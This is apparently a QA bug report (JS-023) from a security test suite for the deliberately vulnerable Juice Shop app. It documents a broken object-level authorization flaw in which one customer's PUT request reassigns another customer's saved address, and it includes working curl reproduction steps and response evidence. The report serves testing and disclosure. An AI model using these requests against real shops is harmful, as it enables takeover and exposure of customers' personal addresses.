# JS-023 A customer can change another customer's address and take it over

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-27                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API1:2023 Broken Object Level Authorization                                               |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/access-control.spec.ts` (`DEFECTS.addressTakeover`)                                          |

## Preconditions

Two signed-in customers, A and B. A has one saved address.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
# Customer A saves an address.
ADDR_A=$(curl -s -X POST "$BASE/api/Addresss" -H "Authorization: Bearer $TOKEN_A" -H 'Content-Type: application/json' \
  -d '{"fullName":"Customer A","mobileNum":5551234567,"zipCode":"10115","streetAddress":"1 Test Street","city":"Berlin","state":"BE","country":"Germany"}' \
  | jget data.id)
# Customer B changes the city of A's address.
curl -s -w '\nHTTP %{http_code}\n' -X PUT "$BASE/api/Addresss/$ADDR_A" -H "Authorization: Bearer $TOKEN_B" \
  -H 'Content-Type: application/json' -d '{"city":"Elsewhere"}'
# A can no longer read the address; it is now in B's address book.
curl -s -w '\nHTTP %{http_code}\n' "$BASE/api/Addresss/$ADDR_A" -H "Authorization: Bearer $TOKEN_A"
curl -s "$BASE/api/Addresss" -H "Authorization: Bearer $TOKEN_B" | jget data.0
# Clean up with B's token, the address's new owner.
curl -s -o /dev/null -w 'HTTP %{http_code}\n' -X DELETE "$BASE/api/Addresss/$ADDR_A" -H "Authorization: Bearer $TOKEN_B"
```

## Expected

The `PUT` is refused with HTTP 403 (or 404). A's address keeps its city and stays in A's address book.

## Actual

HTTP 200. The address now has B's `UserId` and the new city. A gets HTTP 400 "Malicious activity detected." when
reading it, and it is listed in B's address book.

## Evidence

User ids: A = 515, B = 516.

```text
{"status":"success","data":{"UserId":516,"id":117,"fullName":"Customer A","mobileNum":5551234567,"zipCode":"10115","streetAddress":"1 Test Street","city":"Elsewhere","state":"BE","country":"Germany","createdAt":"2026-12-07T16:50:45.033Z","updatedAt":"2026-12-07T16:50:45.514Z"}}
HTTP 200
{"status":"error","data":"Malicious activity detected."}
HTTP 400
{"UserId":516,"id":117,"fullName":"Customer A","mobileNum":5551234567,"zipCode":"10115","streetAddress":"1 Test Street","city":"Elsewhere","state":"BE","country":"Germany","createdAt":"2026-12-07T16:50:45.033Z","updatedAt":"2026-12-07T16:50:45.514Z"}
```

## Impact

Any customer can rewrite any other customer's delivery address and make it their own: the owner loses it from their
address book, and the attacker learns the full address in the response. Address ids are sequential, so every address
in the shop is reachable. Read and delete are refused (US-27's other tests pass); only `PUT` checks nothing. The same
endpoint also accepts an empty `fullName`.
